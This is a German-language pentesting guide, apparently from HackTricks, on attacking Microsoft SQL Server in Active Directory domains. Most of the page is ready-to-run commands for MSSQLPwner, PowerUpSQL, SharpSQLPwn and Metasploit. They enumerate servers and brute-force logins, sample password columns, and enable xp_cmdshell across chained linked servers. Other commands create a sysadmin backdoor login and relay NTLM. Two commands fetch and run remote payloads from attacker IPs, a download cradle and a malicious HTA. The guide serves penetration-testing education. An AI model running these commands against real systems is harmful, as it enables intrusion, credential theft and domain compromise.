# <span class="translation-source-anchor" id="mssql-ad-abuse"></span>MSSQL-Missbrauch über AD

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="mssql-enumeration--discovery"></span>**MSSQL-Aufzählung / Erkennung**

### Python

Das Tool [MSSQLPwner](https://github.com/ScorpionesLabs/MSSqlPwner) basiert auf Impacket. Es unterstützt die Authentifizierung mit Kerberos-Tickets und Angriffe über Linked-Server-Ketten.<sup>[[1]](#references)</sup>

<figure><img src="https://raw.githubusercontent.com/ScorpionesLabs/MSSqlPwner/main/assets/interractive.png"></figure>
  
```shell
# Interactive mode
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth interactive

# Interactive mode with 2 depth level of impersonations

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -max-impersonation-depth 2 interactive

# Executing custom assembly on the current server with windows authentication and executing hostname command

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth custom-asm hostname

# Executing custom assembly on the current server with windows authentication and executing hostname command on the SRV01 linked server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 custom-asm hostname

# Executing the hostname command using stored procedures on the linked SRV01 server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 exec hostname

# Executing the hostname command using stored procedures on the linked SRV01 server with sp_oacreate method

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 exec "cmd /c mshta http://192.168.45.250/malicious.hta" -command-execution-method sp_oacreate

# Issuing NTLM relay attack on the SRV01 server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on chain ID 2e9a3696-d8c2-4edd-9bcc-2908414eeb25

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -chain-id 2e9a3696-d8c2-4edd-9bcc-2908414eeb25 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on the local server with custom command

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth ntlm-relay 192.168.45.250

# Executing direct query

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth direct-query "SELECT CURRENT_USER"

# Retrieving password from the linked server DC01

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-server DC01 retrive-password

# Execute code using custom assembly on the linked server DC01

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-server DC01 inject-custom-asm SqlInject.dll

# Bruteforce using tickets, hashes, and passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt -hl hashes.txt -pl passwords.txt

# Bruteforce using hashes, and passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt -pl passwords.txt

# Bruteforce using tickets against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt

# Bruteforce using passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -pl passwords.txt

# Bruteforce using hashes against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt

```

### <span class="translation-source-anchor" id="enumerating-from-the-network-without-domain-session"></span>Aufzählung über das Netzwerk ohne Domänensitzung

```

# Interactive mode

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth interactive

```

---
### PowerShell

Das PowerShell-Modul [PowerUpSQL](https://github.com/NetSPI/PowerUpSQL) bietet Funktionen zur Erkennung, Überprüfung und Ausnutzung von SQL-Server-Umgebungen.<sup>[[2]](#references)</sup>

```bash
Import-Module .\PowerupSQL.psd1
```

### <span class="translation-source-anchor" id="enumerating-from-the-network-without-domain-session-1"></span>Aufzählung über das Netzwerk ohne Domänensitzung

```bash
# Get local MSSQL instance (if any)
Get-SQLInstanceLocal
Get-SQLInstanceLocal | Get-SQLServerInfo

#If you don't have an AD account, you can try to find MSSQL instances by scanning via UDP
#First, you will need a list of hosts to scan
Get-Content c:\temp\computers.txt | Get-SQLInstanceScanUDP –Verbose –Threads 10

#If you have some valid credentials and you have discovered valid MSSQL hosts you can try to login into them
#The discovered MSSQL servers must be on the file: C:\temp\instances.txt
Get-SQLInstanceFile -FilePath C:\temp\instances.txt | Get-SQLConnectionTest -Verbose -Username test -Password test
```

### <span class="translation-source-anchor" id="enumerating-from-inside-the-domain"></span>Aufzählung innerhalb der Domäne

```bash
# Get local MSSQL instance (if any)
Get-SQLInstanceLocal
Get-SQLInstanceLocal | Get-SQLServerInfo

#Get info about valid MSQL instances running in domain
#This looks for SPNs that starts with MSSQL (not always is a MSSQL running instance)
Get-SQLInstanceDomain | Get-SQLServerinfo -Verbose

# Try dictionary attack to login
Invoke-SQLAuditWeakLoginPw

# Search SPNs of common software and try the default creds
Get-SQLServerDefaultLoginPw 

#Test connections with each one
Get-SQLInstanceDomain | Get-SQLConnectionTestThreaded -verbose

#Try to connect and obtain info from each MSSQL server (also useful to check connectivity)
Get-SQLInstanceDomain | Get-SQLServerInfo -Verbose

# Get DBs, test connections and get info in one line
Get-SQLInstanceDomain | Get-SQLConnectionTest | ? { $_.Status -eq "Accessible" } | Get-SQLServerInfo
```

## <span class="translation-source-anchor" id="mssql-basic-abuse"></span>Grundlegender MSSQL-Missbrauch

### <span class="translation-source-anchor" id="access-db"></span>Zugriff auf die Datenbank

```bash
# List databases
Get-SQLInstanceDomain | Get-SQLDatabase

# List tables in a DB you can read
Get-SQLInstanceDomain | Get-SQLTable -DatabaseName DBName

# List columns in a table
Get-SQLInstanceDomain | Get-SQLColumn -DatabaseName DBName -TableName TableName

# Get some sample data from a column in a table (columns username & password in the example)
Get-SQLInstanceDomain | Get-SQLColumnSampleData -Keywords "username,password" -Verbose -SampleSize 10

#Perform a SQL query
Get-SQLQuery -Instance "sql.domain.io,1433" -Query "select @@servername"

#Dump an instance (a lot of CSVs are generated in the current directory)
Invoke-SQLDumpInfo -Verbose -Instance "dcorp-mssql"

# Search keywords in columns trying to access the MSSQL DBs
## This won't use trusted SQL links
Get-SQLInstanceDomain | Get-SQLConnectionTest | ? { $_.Status -eq "Accessible" } | Get-SQLColumnSampleDataThreaded -Keywords "password" -SampleSize 5 | select instance, database, column, sample | ft -autosize
```

### MSSQL-RCE

Es ist möglicherweise auch möglich, über `xp_cmdshell` auf dem MSSQL-Host **Befehle auszuführen** .<sup>[[5]](#references)</sup>

```bash
Invoke-SQLOSCmd -Instance "srv.sub.domain.local,1433" -Command "whoami" -RawResults
# Invoke-SQLOSCmd automatically checks if xp_cmdshell is enable and enables it if necessary
```

Auf der im **folgenden Abschnitt erwähnten Seite erfahren Sie, wie Sie dies manuell durchführen.**

### <span class="translation-source-anchor" id="mssql-basic-hacking-tricks"></span>Grundlegende MSSQL-Hacking-Tricks


{{#ref}}
../../network-services-pentesting/pentesting-mssql-microsoft-sql-server/
{{#endref}}

## <span class="translation-source-anchor" id="mssql-trusted-links"></span>Vertrauenswürdige MSSQL-Verknüpfungen

Wenn eine MSSQL-Instanz einer anderen über eine Linked-Server-Konfiguration vertraut, kann ein Benutzer mit ausreichenden Berechtigungen **diese Vertrauensbeziehung nutzen, um Abfragen auf der anderen Instanz auszuführen**. Diese Verknüpfungen lassen sich verketten, sodass möglicherweise ein falsch konfigurierter Server erreicht wird, auf dem der Benutzer Befehle ausführen kann.<sup>[[3]](#references)</sup>

**Die Verbindungen zwischen Datenbanken funktionieren auch über Forest-Vertrauensstellungen hinweg.**

### <span class="translation-source-anchor" id="powershell-abuse"></span>PowerShell-Missbrauch

```bash
#Look for MSSQL links from an accessible instance
Get-SQLServerLink -Instance dcorp-mssql -Verbose #Check for DatabaseLinkId > 0

#Crawl trusted links, starting from the given one (the user being used by the MSSQL instance is also specified)
Get-SQLServerLinkCrawl -Instance mssql-srv.domain.local -Verbose

#If you are sysadmin in some trusted link you can enable xp_cmdshell with:
Get-SQLServerLinkCrawl -instance "<INSTANCE1>" -verbose -Query 'EXECUTE(''sp_configure ''''xp_cmdshell'''',1;reconfigure;'') AT "<INSTANCE2>"'

#Execute a query in all linked instances (try to execute commands), output should be in CustomQuery field
Get-SQLServerLinkCrawl -Instance mssql-srv.domain.local -Query "exec master..xp_cmdshell 'whoami'"

#Obtain a shell
Get-SQLServerLinkCrawl -Instance dcorp-mssql  -Query 'exec master..xp_cmdshell "powershell iex (New-Object Net.WebClient).DownloadString(''http://172.16.100.114:8080/pc.ps1'')"'

#Check for possible vulnerabilities on an instance where you have access
Invoke-SQLAudit -Verbose -Instance "dcorp-mssql.dollarcorp.moneycorp.local"

#Try to escalate privileges on an instance
Invoke-SQLEscalatePriv –Verbose –Instance "SQLServer1\Instance1"

#Manual trusted-link query
Get-SQLQuery -Instance "sql.domain.io,1433" -Query "select * from openquery(""sql2.domain.io"", 'select * from information_schema.tables')"
## Enable xp_cmdshell and check it
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'SELECT * FROM OPENQUERY("sql2.domain.io", ''SELECT * FROM sys.configurations WHERE name = ''''xp_cmdshell'''''');'
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'EXEC(''sp_configure ''''show advanced options'''', 1; reconfigure;'') AT [sql.rto.external]'
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'EXEC(''sp_configure ''''xp_cmdshell'''', 1; reconfigure;'') AT [sql.rto.external]'
## If you see the results of @@selectname, it worked
Get-SQLQuery -Instance "sql.rto.local,1433" -Query 'SELECT * FROM OPENQUERY("sql.rto.external", ''select @@servername; exec xp_cmdshell ''''powershell whoami'''''');'
```

Ein weiteres verwendbares Tool ist [**SharpSQLPwn**](https://github.com/lefayjey/SharpSQLPwn):<sup>[[6]](#references)</sup>

```bash
SharpSQLPwn.exe /modules:LIC /linkedsql:<fqdn of SQL to exeecute cmd in> /cmd:whoami /impuser:sa
# Cobalt Strike
inject-assembly 4704 ../SharpCollection/SharpSQLPwn.exe /modules:LIC /linkedsql:<fqdn of SQL to exeecute cmd in> /cmd:whoami /impuser:sa
```

### Metasploit

Mit Metasploit können Sie ganz einfach nach vertrauenswürdigen Verknüpfungen suchen.

```bash
#Set username, password, windows auth (if using AD), IP...
msf> use exploit/windows/mssql/mssql_linkcrawler
[msf> set DEPLOY true] #Set DEPLOY to true if you want to abuse the privileges to obtain a meterpreter session
```

Metasploit versucht, ausschließlich die Funktion `OPENQUERY()` auszunutzen. Wenn die Befehlsausführung über `OPENQUERY()` fehlschlägt, versuchen Sie es **manuell** mit der `EXECUTE`-Methode, wie unten beschrieben.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="manual---openquery"></span>Manuell – Openquery()

Unter **Linux** können Sie mit **sqsh** und **mssqlclient.py.** eine MSSQL-Konsolen-Shell erhalten.

Unter **Windows** können Sie die Links ebenfalls finden und Befehle manuell ausführen, indem Sie einen **MSSQL-Client wie** [**HeidiSQL**](https://www.heidisql.com) verwenden.<sup>[[7]](#references)</sup>

_Mit Windows-Authentifizierung anmelden:_

![Metasploit – Manuell – Openquery(): Mit Windows-Authentifizierung anmelden](<../../images/image (808).png>)

#### <span class="translation-source-anchor" id="find-trustable-links"></span>Vertrauenswürdige Links finden

```sql
select * from master..sysservers;
EXEC sp_linkedservers;
```

![Manuell – Openquery() – Vertrauenswürdige Links finden: EXEC sp linkedservers;](<../../images/image (716).png>)

#### <span class="translation-source-anchor" id="execute-queries-in-trustable-link"></span>Abfragen über einen vertrauenswürdigen Link ausführen

Führen Sie Abfragen über den Link aus (Beispiel: Weitere Links in der neu zugänglichen Instanz finden):

```sql
select * from openquery("dcorp-sql1", 'select * from master..sysservers')
```

> [!WARNING]
> Achten Sie darauf, wo doppelte und einfache Anführungszeichen verwendet werden; es ist wichtig, sie genau so einzusetzen.

![Vertrauenswürdige Links finden – Abfragen über einen vertrauenswürdigen Link ausführen: Achten Sie darauf, wo doppelte und einfache Anführungszeichen verwendet werden; es ist wichtig, sie genau so einzusetzen](<../../images/image (643).png>)

Sie können diese Ketten vertrauenswürdiger Links manuell weiterverfolgen.

```sql
# First level RCE
SELECT * FROM OPENQUERY("<computer>", 'select @@servername; exec xp_cmdshell ''powershell -w hidden -enc blah''')

# Second level RCE
SELECT * FROM OPENQUERY("<computer1>", 'select * from openquery("<computer2>", ''select @@servername; exec xp_cmdshell ''''powershell -enc blah'''''')')
```

Wenn Sie Aktionen wie `exec xp_cmdshell` nicht über `OPENQUERY()` ausführen können, versuchen Sie es mit der Methode `EXECUTE`.

### <span class="translation-source-anchor" id="manual---execute"></span>Manuell – EXECUTE

Sie können vertrauenswürdige Links auch mit `EXECUTE` missbrauchen:

```bash
#Create user and give admin privileges
EXECUTE('EXECUTE(''CREATE LOGIN hacker WITH PASSWORD = ''''P@ssword123.'''' '') AT "DOMINIO\SERVER1"') AT "DOMINIO\SERVER2"
EXECUTE('EXECUTE(''sp_addsrvrolemember ''''hacker'''' , ''''sysadmin'''' '') AT "DOMINIO\SERVER1"') AT "DOMINIO\SERVER2"
```

## <span class="translation-source-anchor" id="local-privilege-escalation"></span>Lokale Rechteausweitung

Das **MSSQL-Dienstkonto** verfügt häufig über das Benutzerrecht **`SeImpersonatePrivilege`** , mit dem das Konto nach der Authentifizierung einen Client imitieren kann.

Eine Strategie, die viele Autoren entwickelt haben, besteht darin, einen SYSTEM-Dienst dazu zu zwingen, sich bei einem vom Angreifer eingerichteten betrügerischen Dienst oder Man-in-the-Middle-Dienst zu authentifizieren. Dieser betrügerische Dienst kann dann den SYSTEM-Dienst imitieren, während dieser versucht, sich zu authentifizieren.

[SweetPotato](https://github.com/CCob/SweetPotato) bündelt mehrere dieser Techniken und kann mit dem Befehl `execute-assembly` von Beacon ausgeführt werden.<sup>[[8]](#references)</sup>



### <span class="translation-source-anchor" id="sccm-management-point-ntlm-relay-osd-secret-extraction"></span>NTLM-Relay über den SCCM Management Point (Extraktion von OSD-Geheimnissen)
Erfahren Sie, wie die standardmäßigen SQL-Rollen von SCCM-**Management Points** missbraucht werden können, um Network-Access-Account- und Task-Sequence-Geheimnisse direkt aus der Standortdatenbank auszulesen:

{{#ref}}
sccm-management-point-relay-sql-policy-secrets.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [ScorpionesLabs – MSSqlPwner](https://github.com/ScorpionesLabs/MSSqlPwner)
- [2] [NetSPI – PowerUpSQL](https://github.com/NetSPI/PowerUpSQL)
- [3] [Microsoft Learn – Verknüpfte Server (Datenbankmodul)](https://learn.microsoft.com/en-us/sql/relational-databases/linked-servers/linked-servers-database-engine?view=sql-server-ver17)
- [4] [Microsoft-Dokumentation – OPENQUERY](https://learn.microsoft.com/en-us/sql/t-sql/functions/openquery-transact-sql?view=sql-server-ver17)
- [5] [Microsoft Learn – Serverkonfigurationsoption xp_cmdshell](https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/xp-cmdshell-server-configuration-option?view=sql-server-ver17)
- [6] [lefayjey – SharpSQLPwn](https://github.com/lefayjey/SharpSQLPwn)
- [7] [HeidiSQL](https://www.heidisql.com)
- [8] [CCob – SweetPotato](https://github.com/CCob/SweetPotato)

{{#include ../../banners/hacktricks-training.md}}
